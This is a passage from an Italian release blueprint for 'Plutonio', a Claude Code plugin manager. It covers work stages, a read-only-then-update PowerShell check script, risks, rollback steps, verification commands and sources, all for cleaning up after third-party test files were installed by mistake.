Non serve una decisione nuova per: togliere `howardhsieh` (approvazione 2), la regola dei componenti nominati e la regola sugli hook (D-54), la diagnosi in sola lettura (approvazione 4), la Pulizia (un sì al momento, come da D-39 e D-40). Resta il sì scritto per ogni prova sul PC.

## 12. Ordine di lavoro

| Tappa | Contenuto | Sì di Valerio |
|---|---|---|
| 1.1.0 | Diagnosi sul PC in sola lettura (§6.3) con `r11_windows.ps1 -Step check`, eseguito da Valerio in PowerShell. Esito nel documento dei risultati; la correzione di §6.4 punto 6 si sceglie da qui | Sì per la prova |
| 1.1.1 | Requisiti in `docs/requirements-matrix.md` e casi T-47…T-60 in `specs/acceptance-criteria.md`; decisioni D-55…D-57 in `memory/decisions.md` | No (dopo l'approvazione del blueprint) |
| 1.1.2 | Schema della base con `components`, esempi validi e non validi; `validate_schemas.py` | No |
| 1.1.3 | Base: via `howardhsieh/agent-security-skills`; `components` per le 30 schede intere, alla fonte e al commit fissato, con data di verifica; rapporto delle voci non risolte | No |
| 1.1.4 | `expected_for` per nome; ritiro in `seed_base`; voci senza commit (T-48, T-49) | No |
| 1.1.5 | «Prepara tutto» solo nominati; radici di prova mai installabili; verifica dalla radice del plugin; nuova regola in `audit-rules.md`; `audit_corpus` prima e dopo (T-50, T-51, T-52) | No |
| 1.1.6 | Copia col consenso e parti eseguibili in attesa (T-53); prova S-07 completa (T-47) | No |
| 1.1.7 | `plutonio-brain`: messaggio, `--diagnose`, modo ridotto, attesa, argomenti in `add_brain`, controllo con gli argomenti registrati; ramo H1 o H2 secondo la diagnosi (T-54, T-55, T-56) | No |
| 1.1.8 | «Ripara» 1.1.0 e ponte congelato (T-57) | No |
| 1.1.9 | Pulizia: comandi, rapporto, quarantena, ritorno indietro, pannello e Panoramica; prova nel browser (T-58) | No |
| 1.1.10 | Evento d'incidente e sezione nel documento dei risultati (T-59) | No |
| 1.1.11 | Versione 1.1.0 in tutti i `Cargo.toml` e in `desktop/tauri.conf.json`; `cargo test`, e2e, `check_ui_text.py`, `list_dependencies.py`; build su NZXT con `build_windows.ps1`; `r11_windows.ps1 -Step update`; poi Valerio preme «Ripara» e, voce per voce, la Pulizia; `r11_windows.ps1 -Step after` (T-60) | Sì per l'aggiornamento, per «Ripara» e per ogni voce della Pulizia su file di Claude Code |
| 1.1.12 | Documenti: `architecture/generation-rules.md` (G-03 sostituita da D-54: eccezione nominata `plutonio-hooks`, hook di terzi solo dal registro); `architecture/security-model.md` (file di prova di terzi installati come minaccia, permessi e Windows senza sandbox dei comandi, procedura per gli incidenti, precisazione D-40); `architecture/audit-rules.md` (regola delle radici di prova, misura dalla radice del plugin, insieme `2026-12-12.1`); `CLAUDE.md` (fase corrente 1.1.0, D-54 e precisazione del D-40 nel «Serve sempre il consenso», nuovi comandi verificati, script `r11`); `docs/release-1.0-results.md` (esito delle 1.0.4–1.0.6 sul PC, anche «non provato»; numero D-50 mancante); `README.md`, `memory/progress.md` | No |

## 13. Script per il PC: `execution/scripts/r11_windows.ps1`

Lanciato da Valerio in PowerShell (la modalità automatica di Claude Code sul PC lo rifiuta), dalla radice del repository. Sul PC niente commit né push. Rapporto JSON in `.tmp\r11\<passo>-report.json`, righe PASS/FAIL come `p9_08_windows.ps1`.

- **`-Step check`** (prima del codice, sola lettura): `claude plugin list --json` e `claude mcp list` (i tre campioni e gli `agentsec-*` assenti); `claude mcp get plutonio-brain`; i controlli del §6.3; elenco (solo nomi) di `plutonio-local\plugins\`, della cache `plutonio-local` e di `.tmp\quarantena-2026-12-12\`; `marketplace.json` di `plutonio-local` con il numero di voci; conteggio delle righe dei tre plugin nei dati di Plutonio, **sulla copia** in `.tmp\r11\`. Non cambia nulla: niente scritture fuori da `.tmp\r11\`, niente avvio dell'app.
- **`-Step update`** (dopo `build_windows.ps1`): conserva prima l'installatore 1.0.6 in `.tmp\r11\rollback\` se c'è ancora; installa la 1.1.0 come `p9_08_windows.ps1` (stesso modo, per utente, silenzioso); apre l'app una volta; controlla versione 1.1.0, schema ancora 9, componenti, progetti e registro rimasti, catena del registro intatta, evento d'incidente presente una volta, voce `howardhsieh` assente, `plutonio-mcp.exe` uguale al compilato, `plutonio-mcp --diagnose` sui dati veri **con gli argomenti registrati**. Non preme «Ripara», non pulisce, non cambia Claude Code.
- **`-Step after`** (dopo «Ripara» e la Pulizia fatti da Valerio nell'app): `claude mcp list` con `plutonio-brain` «Connected»; 10 avvii di fila del connettore con gli argomenti registrati (MC-01); con una cartella dei dati inesistente il connettore dà la frase chiara (ER-04); plugin `plutonio` e `rules/plutonio.md` com'erano prima di «Ripara» (impronte confrontate con quelle di `-Step check`); anteprima della Pulizia vuota o con le sole voci che Valerio ha lasciato.

## 14. Rischi

- **La causa del guasto del connettore non è certa** [INF]: la diagnosi potrebbe trovare un terzo motivo. Le correzioni comuni del §6.4 (messaggio, modo ridotto, argomenti, Panoramica onesta) valgono comunque e rendono visibile la causa vera.
- **Database rovinato** (se H2 è vera): per questo il controllo di integrità su una copia sta nella prima tappa. Se è rovinato ci si ferma e si propone il ripristino dall'ultima copia di sicurezza verificata, col sì.
- **La regola delle cartelle di prova blocca componenti veri:** si misura con `audit_corpus` e si risolve con eccezioni per nome nella scheda.
- **Schede intere senza `components`:** finché non sono risolte non coprono nulla, quindi alcune voci della base smettono di installarsi in automatico su un PC nuovo. È voluto (D-54); il rapporto le elenca.
- **Plugin con hook in attesa fino alla 1.5.0:** su un PC nuovo mancheranno, per esempio, i plugin della base che hanno hook. Su NZXT restano quelli già installati.
- **Pulizia che sposta file letti da Claude Code:** solo con un sì per voce, solo dentro gli elenchi di Plutonio, sempre con quarantena e ritorno indietro.
- **Vale-Lab non ispezionato** (rimandato da Valerio): potrebbe avere gli stessi campioni. La Pulizia e la diagnosi della 1.1.0 servono anche lì quando Valerio lo deciderà.
- **Numeri delle regole e dei casi:** «S-07» ha due significati (§10); il numero della nuova regola di verifica si fissa leggendo `audit-rules.md` alla tappa 1.1.5.

## 15. Ritorno indietro

- **App:** reinstallare la 1.0.6 con l'installatore conservato da `-Step update` (o ricompilato dal commit `c9b5fbb`) con `p9_08_windows.ps1`. I dati restano alla versione 9 (nessuna migrazione nella 1.1.0), quindi la 1.0.6 li apre. **Avvertenza:** con la 1.0.6 non premere «Prepara tutto» né «Ripara»: il vecchio `seed_base` rimetterebbe la voce `howardhsieh` e il vecchio `expected_for` riaprirebbe la strada.
- **Pulizia:** «Rimetti com'era» ripristina la copia di sicurezza fatta prima e riporta le cartelle dalla quarantena; a mano, il rapporto JSON elenca ogni spostamento.
- **Connettore:** `claude mcp remove plutonio-brain` e nuova aggiunta con la versione precedente; oppure lasciarlo: il modo ridotto non scrive nulla.
- **Decisioni:** V-1, V-2 e V-3 si possono revocare con una decisione successiva; D-54 resta.

## 16. Comandi verificati da eseguire

Da rieseguire e scrivere con esito e data in `docs/release-1.1-results.md` (i comandi sono quelli della sezione «Comandi verificati» di `CLAUDE.md`; nessuno è stato eseguito per scrivere questo blueprint):

- `cd app && cargo test` — tutte le prove del core e dei moduli, comprese T-47…T-59.
- `cd app && cargo build -p plutonio-devbridge && cd ui && npm ci && PLAYWRIGHT_PATH=<percorso di playwright> node e2e/run.mjs` — prova end-to-end delle schermate (Pulizia, «Ripara» 1.1.0); oggi 55/55.
- `python3 execution/validation/validate_schemas.py` — schema della base con `components`.
- `cd app && cargo run --release -p plutonio-core --example audit_corpus -- <corpus> <rapporto.json>` — prima e dopo la regola delle radici di prova.
- `python3 execution/scripts/check_ui_text.py` — testi nuovi in italiano semplice.
- `python3 execution/scripts/list_dependencies.py` — nessuna dipendenza nuova attesa; se `GetCurrentPackageFullName` richiede un crate Windows nuovo, si dichiara con licenza.
- Sul PC, col sì: `execution/scripts/build_windows.ps1`, poi `execution/scripts/r11_windows.ps1 -Step check | update | after`.

## 17. Fonti verificate il 2026-12-12

- Virtualizzazione di `AppData` per le app desktop in pacchetto MSIX (file nuovi in una cartella privata del pacchetto, letti prima di quelli veri; modifiche ai file esistenti nel posto vero): https://learn.microsoft.com/windows/msix/desktop/desktop-to-uwp-behind-the-scenes#file-system e https://learn.microsoft.com/windows/msix/desktop/flexible-virtualization. Da verificare alla tappa 1.1.0: se Claude Code su NZXT gira dentro un pacchetto e se i processi figli ereditano la virtualizzazione.
- Da verificare alla tappa 1.1.7, prima di usarli: `SQLITE_FCNTL_PERSIST_WAL` (https://www.sqlite.org/c3ref/c_fcntl_begin_atomic_write.html) e `GetCurrentPackageFullName` (documentazione Win32 su Microsoft Learn).
- Fatti dell'incidente e del PC: `nuova-architettura/10-sicurezza.md` §2–§3 (repository `howardhsieh/agent-security-skills` letto in sola lettura al commit `12dd0d9` il 2026-12-12) e controllo in sola lettura su NZXT del 2026-12-12, riferito dalla sessione principale.
